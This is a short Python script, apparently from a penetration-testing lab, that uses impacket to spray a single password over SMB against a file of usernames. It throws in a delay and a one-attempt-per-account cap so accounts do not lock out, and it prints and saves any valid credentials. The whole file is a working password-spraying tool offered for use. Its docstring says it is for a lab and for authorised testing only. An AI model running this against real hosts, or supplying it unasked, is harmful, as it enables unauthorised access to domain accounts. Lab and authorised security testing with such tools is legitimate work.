#!/usr/bin/env python3
"""Single-password spray over SMB, with an explicit one-attempt-per-account cap.

This is the same shape as a NetExec/CrackMapExec `smb --pass-pol` style spray:
validate one password across many accounts, and stop before the lockout
threshold is reached. The lab policy is 5 attempts / 15 minutes, so a single
attempt per account cannot lock anyone out.

Only use this against a system you are authorised to test.
"""

from __future__ import annotations

import argparse
import json
import sys
import time

from impacket.smbconnection import SMBConnection, SessionError


def attempt(host: str, domain: str, user: str, password: str, timeout: int = 10) -> str:
    """Return 'valid', 'invalid' or 'error:<detail>'."""
    try:
        conn = SMBConnection(host, host, sess_port=445, timeout=timeout)
        try:
            conn.login(user, password, domain)
            conn.logoff()
            return "valid"
        finally:
            try:
                conn.close()
            except Exception:  # noqa: BLE001
                pass
    except SessionError as exc:
        message = str(exc)
        if "STATUS_LOGON_FAILURE" in message or "STATUS_ACCOUNT_RESTRICTION" in message:
            return "invalid"
        if "STATUS_ACCOUNT_LOCKED_OUT" in message:
            return "locked"
        return f"error:{message}"
    except Exception as exc:  # noqa: BLE001 - network / protocol errors
        return f"error:{exc.__class__.__name__}: {exc}"


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default="127.0.0.1")
    ap.add_argument("--domain", default="LAB")
    ap.add_argument("--users-file", required=True)
    ap.add_argument("--password", required=True)
    ap.add_argument("--delay", type=float, default=0.3, help="seconds between attempts")
    ap.add_argument("--json-out", default="")
    args = ap.parse_args()

    with open(args.users_file, encoding="utf-8") as fh:
        users = [line.strip() for line in fh
                 if line.strip() and not line.startswith("#")]

    results = []
    valid = []
    for user in users:
        outcome = attempt(args.host, args.domain, user, args.password)
        results.append({"user": user, "outcome": outcome})
        marker = "+" if outcome == "valid" else "-"
        print(f"[{marker}] {user:<16} {outcome}")
        if outcome == "valid":
            valid.append(user)
        time.sleep(args.delay)

    print()
    print(f"[*] password tried : {args.password}")
    print(f"[*] accounts tried : {len(users)}")
    print(f"[*] valid          : {len(valid)} {valid if valid else ''}")

    if args.json_out:
        with open(args.json_out, "w", encoding="utf-8") as fh:
            json.dump({"password": args.password, "attempts": results,
                       "valid": valid}, fh, indent=2)
            fh.write("\n")

    return 0 if valid else 1


if __name__ == "__main__":
    raise SystemExit(main())
